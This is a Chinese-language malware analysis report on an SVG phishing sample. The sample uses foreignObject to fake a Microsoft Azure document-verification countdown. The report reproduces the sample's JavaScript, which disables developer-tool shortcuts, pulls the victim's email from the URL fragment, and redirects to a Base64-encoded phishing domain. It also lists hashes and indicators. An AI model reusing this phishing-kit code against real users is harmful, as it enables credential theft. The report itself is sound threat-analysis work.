# [sample] WebPhish_SVG_AzureVerify_7b440d8a（SVG `<foreignObject>` 仿微软 Azure 安全文档验证倒计时并经 URL Hash 提取邮箱重定向）

* **攻击类型**：Web SVG 走私钓鱼（SVG `<foreignObject>` Phishing）· 伪造 Microsoft Secure Document Sharing / Azure 安全核验倒计时、屏蔽开发者工具快捷键与 URL Fragment 邮箱透传重定向
* **活跃时间与地区**：2026-03-05 首次捕获 · 面向使用 Microsoft 365 / Azure 企业邮箱的受害者；原始档案未披露具体受害地区、感染规模与涉案金额
* **涉事软件与样本**：
  * **诱饵样本文件名**：`mcasset3.svg`（体积 `6,745` 字节，声明 `viewBox="0 0 1200 800"`）
  * **仿冒品牌**：`Microsoft Secure Document Sharing`、`Microsoft Azure Advanced Security`
  * **恶意家族**：`SVG-AzureDocPhish`
  * **Base64 解码后重定向目标**：`hxxps://logauths[.]spacnassetxx[.]sbs/?CNUxCOCJT=MjMwYzU0ODNkNDU2NDk1ZmI0ZTdmMWU4ZTcxNzFlMmY%3D&s6VHHd=wsF2Xb`（若 URL 锚点存在 `#&chila=<目标邮箱>`，则在其末尾拼接 `encodeURIComponent(finalEmail)`）
  * **SHA-256**：`7b440d8a4734e7ccb94b8279970beaf03583c763afe81fb3d1099f69c046955a`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/SVG-AzureDocPhish_7b440d8a4734_7b440d8a4734e7ccb94b8279970beaf03583c763afe81fb3d1099f69c046955a.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/SVG-AzureDocPhish_7b440d8a4734e7cc.svg`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：SVG 图像附件投递与 `<foreignObject>` HTML 伪装渲染

* **行为序列与强迫交互**：
  1. 攻击者通过邮件或链接投递名为 `mcasset3.svg` 的矢量图文件（在钓鱼链接中常附加 `#&chila=<受害者邮箱>` 片段）。由于 `.svg` 属于常见图形格式，易绕过仅针对 `.html` 附件的传统过滤规则。
  2. 受害者在浏览器中打开 `mcasset3.svg` 后，SVG 内部通过 `<foreignObject x="0" y="0" width="100%" height="100%">` 嵌套完整的 XHTML 页面（设置 `<meta name="robots" content="noindex,nofollow"/>` 防止搜索引擎收录），并绘制微软四色方块图标（红绿蓝黄渐变配 `"MS"` 字样）与绿底认证徽章 `"🔒 Microsoft Azure Advanced Security"`。
* **真实诱骗原话 / 界面文案**：

> **【SVG 仿微软安全核验页面固定文案】**
> * `"Microsoft Secure Document Sharing - Security Verification"`（英语，网页标题：“Microsoft 安全文档共享 - 安全验证”）
> * `"Microsoft Secure Document Sharing"`（英语，主标题：“Microsoft 安全文档共享”）
> * `"Performing advanced security verification for document access..."`（英语，副标题：“正在执行高级安全验证以访问文档……”）
> * `"Estimated time remaining: 0 seconds"`（英语，倒计时栏：“预计剩余时间：0 秒”，运行期从 `10` 秒开始递减）
> * `"🔒 Microsoft Azure Advanced Security"`（英语，底部绿色安全徽章：“🔒 Microsoft Azure 高级安全”）

#### 阶段 2：10 秒分步状态轮播拖延与禁用调试快捷键

* **行为序列与强迫交互**：
  1. 页面加载 `DOMContentLoaded` 后，`<![CDATA[ ... ]]>` 内的 JavaScript 立即屏蔽右键菜单（`contextmenu`）及常见浏览器源码/开发者工具快捷键（`F12`、`Ctrl+Shift+I`、`Ctrl+Shift+J`、`Ctrl+Shift+C`、`Ctrl+U`），阻碍安全人员或有经验的用户直接审查页面源码。
  2. 同时脚本启动 `10` 秒进度条与倒计时（每 `1,000` 毫秒更新一次 `#time-remaining` 与 `#progress-bar`），每隔 `1,000` 毫秒依次切换 4 条“环境初始化→证书校验→权限检查→完成核验”状态文案，营造正在连接微软云安全引擎核验的假象。
* **真实诱骗原话 / 界面文案**：

> **【状态框每秒轮播核验提示语】**
> * `"Initializing secure document environment..."`（英语：“正在初始化安全文档环境……”）
> * `"Verifying Microsoft security certificates..."`（英语：“正在验证 Microsoft 安全证书……”）
> * `"Checking document access permissions..."`（英语：“正在检查文档访问权限……”）
> * `"Finalizing security verification..."`（英语：“正在完成安全验证……”）

#### 阶段 3：读取 URL Fragment 目标邮箱并解码 Base64 自动跳转

* **行为序列与强迫交互**：
  1. 脚本文档内通过 `getParameterUrl()` 读取 `window.location.hash`，正则剥离前缀 `#&?` 后用 `URLSearchParams` 提取 `chila` 参数（源码注释写明 `e.g. #&chila=abc@abc.com`）；利用 URL `#` 锚点仅在本地浏览器生效、不随 HTTP 请求发送给服务器的特点隐藏目标邮箱传递。
  2. 10 秒倒计时结束后，脚本通过 `atob(...)` 解码预设 Base64 字符串得到下游钓鱼 URL `hxxps://logauths[.]spacnassetxx[.]sbs/?CNUxCOCJT=MjMwYzU0ODNkNDU2NDk1ZmI0ZTdmMWU4ZTcxNzFlMmY%3D&s6VHHd=wsF2Xb`。
  3. 若提取到 `finalEmail`，脚本将 `window.location.href` 重定向至 `finalUrl + encodeURIComponent(finalEmail)`，否则直接跳转至 `finalUrl`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（跳转在倒计时归零后自动执行）。

#### 阶段 4：下游非微软域登录窃密页边界

* **行为序列与强迫交互**：
  1. 浏览器最终跳转至新近注册的可疑顶级域 `.sbs` 站点 `logauths[.]spacnassetxx[.]sbs`，依托前置页渲染的微软安全验证过渡感与透传的受害者邮箱参数，继续引导其输入 Microsoft 365 账号密码或发起认证劫持。
  2. 静态实测边界说明：本地 `mcasset3.svg` 样本本身不含 `<form>` 或 `<input type="password">` 控件，全部凭据采集逻辑位于远程跳转目标 `logauths[.]spacnassetxx[.]sbs`（其源码中亦留有钓鱼套件模板注释 `//PUT YOUR LINK HERE`）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（下游 `.sbs` 域名落地页未包含在当前单包 SVG 样本内）。

---

### 真实样本静态逆向与代码对抗特征

* **SVG `<foreignObject>` 嵌套 XHTML 与调试拦截**：
  * 利用标准 SVG 的 `<foreignObject>` 承载完整 HTML/CSS 视觉布局，并通过 CDATA 包裹脚本同时阻止右键与快捷键审查：
```javascript
document.addEventListener("keydown", function(e) {
    if (
        e.key === "F12" ||
        (e.ctrlKey && e.shiftKey && ["i", "j", "c"].includes(e.key.toLowerCase())) ||
        (e.ctrlKey && e.key.toLowerCase() === "u")
    ) {
        e.preventDefault();
    }
});
document.addEventListener("contextmenu", function(e) { e.preventDefault(); });
```
* **URL Hash `chila` 邮箱提取与 Base64 延迟跳转（含钓鱼套件模板注释）**：
```javascript
// Extract "chila" parameter from URL hash (e.g. #&chila=abc@abc.com)
function getParameterUrl() {
    const hash = window.location.hash || "";
    const cleanHash = hash.replace(/^#&?/, "");
    const params = new URLSearchParams(cleanHash);
    return params.get("chila"); // returns email or null
}
const finalEmail = getParameterUrl();
...
setTimeout(function() {
    // Valid Base64 string for your target URL
    const finalUrl = atob("aHR0cHM6Ly9sb2dhdXRocy5zcGFjbmFzc2V0eHguc2JzLz9DTlV4Q09DSlQ9TWpNd1l6VTBPRE5rTkRVMk5EazFabUkwWlRkbU1XVTRaVGN4TnpGbE1tWSUzRCZzNlZISGQ9d3NGMlhi"); //PUT YOUR LINK HERE
    if (finalEmail) {
        window.location.href = finalUrl + encodeURIComponent(finalEmail);
    } else {
        window.location.href = finalUrl;
    }
}, totalDelay * 1000);
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本案为基于真实落地 SVG 样本的静态逆向分析档案）。
* **真实下载样本**：
  * **来源池与情报标签**：`live_malwarebazaar`（家族分类：`SVG-AzureDocPhish`；原始文件名 `mcasset3.svg`）
  * **SHA-256**：`7b440d8a4734e7ccb94b8279970beaf03583c763afe81fb3d1099f69c046955a`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/SVG-AzureDocPhish_7b440d8a4734_7b440d8a4734e7ccb94b8279970beaf03583c763afe81fb3d1099f69c046955a.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/SVG-AzureDocPhish_7b440d8a4734e7cc.svg`
  * **本地历史归档样本路径**：[7b440d8a4734e7ccb94b8279970beaf03583c763afe81fb3d1099f69c046955a.svg](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/7b440d8a4734e7cc/7b440d8a4734e7ccb94b8279970beaf03583c763afe81fb3d1099f69c046955a.svg)
